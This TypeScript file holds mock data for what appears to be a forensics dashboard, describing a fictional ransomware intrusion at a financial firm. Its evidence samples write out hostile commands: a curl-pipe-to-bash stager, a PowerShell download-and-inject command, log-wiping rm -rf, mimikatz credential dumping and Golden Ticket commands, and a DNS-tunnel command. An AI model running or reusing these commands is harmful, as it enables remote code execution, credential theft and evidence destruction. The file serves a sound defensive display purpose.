import { Case, Evidence, Incident, IncidentEvent, GraphData, RiskSummary, ChatMessage } from '../types';

export const MOCK_CASES: Case[] = [
  {
    id: 'CASE-2024-089',
    title: 'Apex Financial Ransomware Infiltration & Lateral Movement',
    description: 'Active breach investigation involving credential stuffing, unauthorized SSH tunneling, and LockBit 3.0 staged payloads on DC-01.',
    investigator: 'Agent Vikram Malhotra (CERT-In)',
    created_at: '2024-10-12T08:30:00Z',
    status: 'IN_PROGRESS',
    evidence_count: 14,
    high_risk_count: 6,
  },
  {
    id: 'CASE-2024-092',
    title: 'Operation ShadowVeil: State-Sponsored Exfiltration',
    description: 'DNS tunneling and encrypted C2 communications detected across core banking perimeter routers.',
    investigator: 'Specialist Ananya Sharma',
    created_at: '2024-10-10T14:15:00Z',
    status: 'OPEN',
    evidence_count: 8,
    high_risk_count: 3,
  },
  {
    id: 'CASE-2024-077',
    title: 'FinTech Cloud Infrastructure S3 Bucket Ransomware Probe',
    description: 'Unusual IAM role assumption from anomalous Tor exit nodes targeting customer KYC databases.',
    investigator: 'Agent Rajesh Varma',
    created_at: '2024-09-28T11:00:00Z',
    status: 'CLOSED',
    evidence_count: 19,
    high_risk_count: 0,
  },
];

export const MOCK_EVIDENCE: Evidence[] = [
  {
    id: 'EVD-9812',
    filename: 'var_log_auth_corrupted.log',
    file_type: 'AUTH_LOG',
    source: 'AUTH_LOG',
    sha256_hash: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    is_tampered: true,
    risk_score: 0.94,
    uploaded_by: 'Agent Vikram Malhotra',
    uploaded_at: '2024-10-12T09:12:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `Oct 12 02:14:03 apex-srv sshd[14209]: Failed password for invalid user admin from 185.220.101.5 port 42391 ssh2
Oct 12 02:14:08 apex-srv sshd[14211]: Accepted publickey for svc_backup from 185.220.101.5 port 42398 ssh2: RSA SHA256:qZ38e...
Oct 12 02:15:44 apex-srv sudo: svc_backup : TTY=pts/2 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/bash -c "rm -rf /var/log/syslog*"
[WARNING: TAMPERING DETECTED: Log timestamps zeroed out at offset 0x0041F0; Cryptographic signature mismatch against immutable store]`,
    nlp_entities: {
      ips: ['185.220.101.5', '192.168.1.45', '10.0.4.12'],
      users: ['svc_backup', 'admin', 'root'],
      commands: ['rm -rf /var/log/syslog*', 'curl -s http://185.220.101.5/stager.sh | bash'],
      domains: ['tor-exit-node.cz', 'malware-dropzone.ru'],
      cves: ['CVE-2024-21413', 'CVE-2023-38606'],
    },
    file_size_bytes: 429184,
  },
  {
    id: 'EVD-9813',
    filename: 'mimikatz_dump_memory.raw',
    file_type: 'MEMORY_DUMP',
    source: 'MEMORY_DUMP',
    sha256_hash: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
    is_tampered: false,
    risk_score: 0.91,
    uploaded_by: 'Forensics Lead R. Kumar',
    uploaded_at: '2024-10-12T10:04:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `LSASS Process Memory Inspection:
Process ID: 648 (lsass.exe)
Module: sekurlsa::logonpasswords
Authentication ID: 0;381920 (00000000:0005d3e0)
User Name: domain_admin_karan
Domain: APEX-CORP
Password Hash (NTLM): 8846f7eaee8fb117ad06bdd830b7586c
[ALERT: Kerberos Ticket Granting Service ticket forged via Golden Ticket technique (T1558.001)]`,
    nlp_entities: {
      ips: ['10.0.0.1', '10.0.0.5'],
      users: ['domain_admin_karan', 'krbtgt'],
      commands: ['sekurlsa::logonpasswords', 'kerberos::golden'],
      cves: ['CVE-2022-37969'],
    },
    file_size_bytes: 2147483648,
  },
  {
    id: 'EVD-9814',
    filename: 'pcap_dns_tunnel_exfil.pcap',
    file_type: 'NETWORK',
    source: 'NETWORK',
    sha256_hash: '5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8',
    is_tampered: false,
    risk_score: 0.85,
    uploaded_by: 'Network Analyst Priya',
    uploaded_at: '2024-10-12T11:30:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `Frame 10842: DNS Query 0x7a91
Source IP: 192.168.1.105 -> Dest IP: 8.8.8.8
DNS Name: MFRGGZDFMY2TMNDB.c2-exfil-node.darkops.io
Entropy score: 4.89 (High entropy base32 encoded payload detected)
Total bytes transferred over port 53: 418.5 MB`,
    nlp_entities: {
      ips: ['192.168.1.105', '8.8.8.8', '195.201.225.10'],
      domains: ['c2-exfil-node.darkops.io', 'ns1.darkops.io'],
      commands: ['iodine -f -P secret 10.0.99.1'],
    },
    file_size_bytes: 54100291,
  },
  {
    id: 'EVD-9815',
    filename: 'powershell_transcription_DC01.log',
    file_type: 'ENDPOINT',
    source: 'ENDPOINT',
    sha256_hash: '4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a',
    is_tampered: false,
    risk_score: 0.78,
    uploaded_by: 'Specialist Ananya Sharma',
    uploaded_at: '2024-10-12T12:45:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `CommandLine: powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA...
Decoded Command: IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.5/stager.ps1'); Invoke-ReflectivePEInjection -PEUrl http://185.220.101.5/payload.dll
Host: DC-01.APEX.INTERNAL
User: APEX-CORP\\svc_backup`,
    nlp_entities: {
      ips: ['185.220.101.5'],
      users: ['svc_backup'],
      commands: ['Invoke-ReflectivePEInjection', 'DownloadString'],
      files: ['payload.dll', 'stager.ps1'],
    },
    file_size_bytes: 84920,
  },
  {
    id: 'EVD-9816',
    filename: 'cloudtrail_iam_escalation.json',
    file_type: 'CLOUD_AUDIT',
    source: 'CLOUD_AUDIT',
    sha256_hash: 'ef2d127de37b942baad06145e54b0c619a1f22327b2ebbcfbec78f5564afe39d',
    is_tampered: false,
    risk_score: 0.52,
    uploaded_by: 'Cloud Sec Engineer Dev',
    uploaded_at: '2024-10-12T13:10:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `{
  "eventVersion": "1.08",
  "userIdentity": { "type": "IAMUser", "userName": "developer_test", "arn": "arn:aws:iam::123456789012:user/developer_test" },
  "eventName": "AttachUserPolicy",
  "eventSource": "iam.amazonaws.com",
  "requestParameters": {
    "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"
  },
  "responseElements": null,
  "sourceIPAddress": "194.26.29.112"
}`,
    nlp_entities: {
      ips: ['194.26.29.112'],
      users: ['developer_test'],
      domains: ['iam.amazonaws.com'],
    },
    file_size_bytes: 14200,
  },
  {
    id: 'EVD-9817',
    filename: 'edr_endpoint_telemetry_win11.csv',
    file_type: 'ENDPOINT',
    source: 'ENDPOINT',
    sha256_hash: '2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae',
    is_tampered: false,
    risk_score: 0.25,
    uploaded_by: 'SOC Tier 2 Harish',
    uploaded_at: '2024-10-12T14:20:00Z',
    case_id: 'CASE-2024-089',
    content_preview: `timestamp,process_name,pid,parent_process,cmdline,integrity_level
2024-10-12T02:18:10Z,svchost.exe,1124,services.exe,svchost.exe -k netsvcs,SYSTEM
2024-10-12T02:18:45Z,conhost.exe,4892,powershell.exe,conhost.exe 0xffffffff -ForceV1,HIGH
2024-10-12T02:19:02Z,whoami.exe,5012,powershell.exe,whoami /all,HIGH`,
    nlp_entities: {
      users: ['SYSTEM'],
      files: ['svchost.exe', 'conhost.exe', 'whoami.exe'],
      commands: ['whoami /all'],
    },
    file_size_bytes: 104592,
  },
];

export const MOCK_INCIDENTS: Incident[] = [
  {
    id: 'INC-401',
    title: 'Domain Controller Privilege Escalation & Ransomware Staging',
    description: 'Attackers leveraged compromised service account svc_backup to dump LSASS memory and stage LockBit 3.0 executable on DC-01.',
    severity: 'CRITICAL',
    status: 'ACTIVE_INVESTIGATION',
    case_id: 'CASE-2024-089',
    created_at: '2024-10-12T02:14:00Z',
  },
  {
    id: 'INC-402',
    title: 'C2 Beaconing via Port 53 Encrypted DNS Channel',
    description: 'Over 400MB of encrypted data exfiltrated to c2-exfil-node.darkops.io.',
    severity: 'HIGH',
    status: 'CONTAINED',
    case_id: 'CASE-2024-089',
    created_at: '2024-10-12T03:45:00Z',
  },
];

export const MOCK_EVENTS: IncidentEvent[] = [
  {
    id: 'EVT-01',
    incident_id: 'INC-401',
    event_type: 'INITIAL_ACCESS',
    description: 'Brute-force SSH spray attempt succeeded against bastion host. Compromised credential for service account svc_backup.',
    timestamp: '2024-10-12T02:14:08Z',
    evidence_ids: ['EVD-9812'],
    actor: '185.220.101.5 (External Attacker)',
    target: 'Bastion-01 (192.168.1.45)',
    severity: 'HIGH',
    mitre_technique: 'Valid Accounts: Local Accounts',
    mitre_id: 'T1078.003',
    details: {
      'Source Geo': 'Bucharest, Romania (Tor Exit)',
      'Protocol': 'SSH-2.0-OpenSSH_8.9p1',
      'Auth Method': 'Stolen Private Key',
    },
  },
  {
    id: 'EVT-02',
    incident_id: 'INC-401',
    event_type: 'DEFENSE_EVASION',
    description: 'Tampering with Linux authentication logs (/var/log/auth.log) and wiping syslog daemon history to conceal intrusion footprints.',
    timestamp: '2024-10-12T02:15:44Z',
    evidence_ids: ['EVD-9812'],
    actor: 'svc_backup (Compromised)',
    target: '/var/log/syslog (Filesystem)',
    severity: 'CRITICAL',
    mitre_technique: 'Indicator Removal on Host: Timestomp / Log Clear',
    mitre_id: 'T1070.002',
    details: {
      'Integrity Alarm': 'Cryptographic SHA-256 mismatch detected by Khoj AI agent',
      'Altered Offsets': '0x0041F0 - 0x0042A0',
    },
  },
  {
    id: 'EVT-03',
    incident_id: 'INC-401',
    event_type: 'CREDENTIAL_ACCESS',
    description: 'In-memory execution of LSASS memory dumping tool via obfuscated PowerShell script to extract Kerberos Golden Ticket hashes.',
    timestamp: '2024-10-12T02:18:10Z',
    evidence_ids: ['EVD-9813', 'EVD-9815'],
    actor: 'powershell.exe PID 4892',
    target: 'lsass.exe (Domain Controller DC-01)',
    severity: 'CRITICAL',
    mitre_technique: 'OS Credential Dumping: LSASS Memory',
    mitre_id: 'T1003.001',
    details: {
      'Target Credential': 'domain_admin_karan (APEX-CORP)',
      'Extracted Hash': 'NTLM: 8846f7eaee8fb...',
      'Evasion Flag': 'AMSI Bypass in memory',
    },
  },
  {
    id: 'EVT-04',
    incident_id: 'INC-401',
    event_type: 'LATERAL_MOVEMENT',
    description: 'WMI/WinRM remote invocation to authenticate across tier-0 Domain Controllers using forged Golden Ticket.',
    timestamp: '2024-10-12T02:35:22Z',
    evidence_ids: ['EVD-9815'],
    actor: 'domain_admin_karan (Impersonated)',
    target: 'DC-01.APEX.INTERNAL (10.0.0.1)',
    severity: 'HIGH',
    mitre_technique: 'Pass the Ticket',
    mitre_id: 'T1550.003',
    details: {
      'Target SPN': 'krbtgt/APEX-CORP',
      'Elevation Status': 'Full Enterprise Admin',
    },
  },
  {
    id: 'EVT-05',
    incident_id: 'INC-402',
    event_type: 'EXFILTRATION',
    description: 'High-entropy base32 encoded data transmission over anomalous DNS queries to foreign nameservers, bypassing firewall filters.',
    timestamp: '2024-10-12T03:12:00Z',
    evidence_ids: ['EVD-9814'],
    actor: 'Workstation WS-105 (192.168.1.105)',
    target: 'c2-exfil-node.darkops.io',
    severity: 'HIGH',
    mitre_technique: 'Exfiltration Over Alternative Protocol: DNS',
    mitre_id: 'T1048.003',
    details: {
      'Volume': '418.5 MB payload',
      'Entropy Rate': '4.89 / 5.0',
      'Port': 'UDP/53',
    },
  },
  {
    id: 'EVT-06',
    incident_id: 'INC-401',
    event_type: 'IMPACT_STAGING',
    description: 'Payload drop detected: LockBit 3.0 ransomware executable staged at C:\\Windows\\Temp\\update_x64.dll prior to Khoj AI containment.',
    timestamp: '2024-10-12T03:44:19Z',
    evidence_ids: ['EVD-9815', 'EVD-9817'],
    actor: 'svchost.exe (Injected thread)',
    target: 'C:\\Windows\\Temp\\update_x64.dll',
    severity: 'CRITICAL',
    mitre_technique: 'Data Encrypted for Impact',
    mitre_id: 'T1486',
    details: {
      'Status': 'Quarantined & Memory Frozen',
      'YARA Match': 'APT_Ransomware_LockBit3_Stager',
    },
  },
];

export const MOCK_GRAPH_DATA: GraphData = {
  nodes: [
    {
      id: 'NODE-ATTACKER-IP',
      label: '185.220.101.5',
      type: 'IP_ADDRESS',
      risk_score: 0.98,
      metadata: { country: 'Romania', org: 'Tor Exit Node', asn: 'AS208294' },
    },
    {
      id: 'NODE-C2-DOMAIN',
      label: 'c2-exfil-node.darkops.io',
      type: 'IP_ADDRESS',
      risk_score: 0.95,
      metadata: { dns_record: 'A 195.201.225.10', entropy: 4.89 },
    },
    {
      id: 'NODE-SVC-USER',
      label: 'svc_backup',
      type: 'USER',
      risk_score: 0.88,
      metadata: { role: 'Service Account', privileges: 'Local Sudo, WinRM' },
    },
    {
      id: 'NODE-ADMIN-USER',
      label: 'domain_admin_karan',
      type: 'USER',
      risk_score: 0.75,
      metadata: { role: 'Enterprise Administrator', compromised: true },
    },
    {
      id: 'NODE-BASTION',
      label: 'Bastion-01 (192.168.1.45)',
      type: 'DEVICE',
      risk_score: 0.82,
      metadata: { os: 'Ubuntu 22.04 LTS', role: 'Perimeter Gateway' },
    },
    {
      id: 'NODE-DC01',
      label: 'DC-01 (Domain Controller)',
      type: 'DEVICE',
      risk_score: 0.92,
      metadata: { os: 'Windows Server 2022', ip: '10.0.0.1' },
    },
    {
      id: 'NODE-WS105',
      label: 'WS-105 (FinTech Workstation)',
      type: 'DEVICE',
      risk_score: 0.65,
      metadata: { os: 'Windows 11 Enterprise', ip: '192.168.1.105' },
    },
    {
      id: 'NODE-EVD-AUTH',
      label: 'var_log_auth.log (Tampered)',
      type: 'EVIDENCE',
      risk_score: 0.94,
      metadata: { sha256: 'e3b0c44298fc...', tampered: true },
    },
    {
      id: 'NODE-EVD-MEM',
      label: 'mimikatz_dump_memory.raw',
      type: 'EVIDENCE',
      risk_score: 0.91,
      metadata: { size: '2.1 GB', type: 'LSASS memory' },
    },
    {
      id: 'NODE-EVD-PCAP',
      label: 'pcap_dns_tunnel_exfil.pcap',
      type: 'EVIDENCE',
      risk_score: 0.85,
      metadata: { volume: '418.5 MB', protocol: 'DNS Tunnel' },
    },
    {
      id: 'NODE-INC-401',
      label: 'INC-401: DC Ransomware Staging',
      type: 'INCIDENT',
      risk_score: 0.99,
      metadata: { severity: 'CRITICAL', mitre: 'T1486 / T1003' },
    },
  ],
  edges: [
    {
      source: 'NODE-ATTACKER-IP',
      target: 'NODE-BASTION',
      relationship: 'SSH_BRUTE_FORCE',
      weight: 3,
    },
    {
      source: 'NODE-ATTACKER-IP',
      target: 'NODE-SVC-USER',
      relationship: 'COMPROMISED_CREDENTIALS',
      weight: 3,
    },
    {
      source: 'NODE-SVC-USER',
      target: 'NODE-BASTION',
      relationship: 'LOGGED_INTO',
      weight: 2,
    },
    {
      source: 'NODE-SVC-USER',
      target: 'NODE-EVD-AUTH',
      relationship: 'WIPED_EVIDENCE',
      weight: 4,
    },
    {
      source: 'NODE-SVC-USER',
      target: 'NODE-DC01',
      relationship: 'LATERAL_MOVEMENT',
      weight: 3,
    },
    {
      source: 'NODE-DC01',
      target: 'NODE-EVD-MEM',
      relationship: 'EXTRACTED_FROM',
      weight: 2,
    },
    {
      source: 'NODE-EVD-MEM',
      target: 'NODE-ADMIN-USER',
      relationship: 'EXPOSED_HASH',
      weight: 4,
    },
    {
      source: 'NODE-ADMIN-USER',
      target: 'NODE-INC-401',
      relationship: 'IMPERSONATED_IN',
      weight: 3,
    },
    {
      source: 'NODE-WS105',
      target: 'NODE-C2-DOMAIN',
      relationship: 'DNS_EXFILTRATION',
      weight: 3,
    },
    {
      source: 'NODE-WS105',
      target: 'NODE-EVD-PCAP',
      relationship: 'RECORDED_BY',
      weight: 2,
    },
    {
      source: 'NODE-INC-401',
      target: 'NODE-DC01',
      relationship: 'TARGETED',
      weight: 4,
    },
  ],
};

export const MOCK_RISK_SUMMARY: RiskSummary = {
  total_evidence: 14,
  high_risk_count: 6,
  medium_risk_count: 5,
  low_risk_count: 3,
  top_suspicious_entities: [
    {
      name: '185.220.101.5',
      type: 'IP_ADDRESS',
      risk_score: 0.98,
      occurrence_count: 142,
    },
    {
      name: 'svc_backup',
      type: 'USER',
      risk_score: 0.88,
      occurrence_count: 89,
    },
    {
      name: 'c2-exfil-node.darkops.io',
      type: 'DOMAIN',
      risk_score: 0.95,
      occurrence_count: 420,
    },
    {
      name: 'domain_admin_karan',
      type: 'USER',
      risk_score: 0.75,
      occurrence_count: 34,
    },
    {
      name: 'DC-01.APEX.INTERNAL',
      type: 'DEVICE',
      risk_score: 0.92,
      occurrence_count: 112,
    },
  ],
};

export const MOCK_CHAT_MESSAGES: ChatMessage[] = [
  {
    role: 'assistant',
    content: `Hello Investigator. I am **Khoj AI**, your autonomous digital forensics copilot powered by Google Gemini.

I have ingested and indexed **14 evidence artifacts** for Case **#CASE-2024-089 (Apex Financial)**. My cryptographic tamper-detection algorithms have identified **1 tampered log file** and **2 critical attack vectors**:
1. Unauthorized SSH entry from \`185.220.101.5\` using service account \`svc_backup\`
2. LSASS memory dumping on Domain Controller \`DC-01\` resulting in Golden Ticket creation
3. Active DNS tunnel exfiltration (418.5 MB) to \`c2-exfil-node.darkops.io\`

How would you like to direct this investigation?`,
    evidence_refs: ['EVD-9812', 'EVD-9813', 'EVD-9814'],
    timestamp: '2024-10-12T14:30:00Z',
    suggested_actions: [
      'Generate Case Summary',
      'Explain evidence tampering in auth.log',
      'Show MITRE ATT&CK killchain',
      'List compromised credentials',
    ],
  },
];
